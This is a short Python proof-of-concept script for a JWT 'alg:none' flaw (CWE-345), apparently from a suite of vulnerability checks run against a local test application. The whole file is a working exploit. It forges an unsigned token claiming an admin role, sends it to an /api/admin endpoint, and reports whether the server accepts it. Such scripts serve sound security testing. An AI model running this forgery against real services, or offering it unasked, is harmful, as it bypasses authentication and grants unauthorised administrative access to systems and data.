"""PoC V02 - JWT alg:none (CWE-345). Forge an admin session with no signature."""
import base64
import json
import os
import sys

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def _b64(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_alg_none(sub: int, role: str) -> str:
    header = _b64({"alg": "none", "typ": "JWT"})
    payload = _b64({"sub": str(sub), "username": "attacker", "role": role})
    return f"{header}.{payload}."  # empty signature


def run(base: str = BASE) -> bool:
    token = forge_alg_none(sub=3, role="admin")
    print(f"[V02] forged alg:none token: {token}")
    r = requests.get(f"{base}/api/admin",
                     headers={"Authorization": f"Bearer {token}"}, timeout=5)
    print(f"[V02] GET /api/admin -> {r.status_code} {r.text.strip()}")
    ok = r.status_code == 200
    print(f"[V02] RESULT: {'VULNERABLE - forged admin accepted' if ok else 'rejected'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
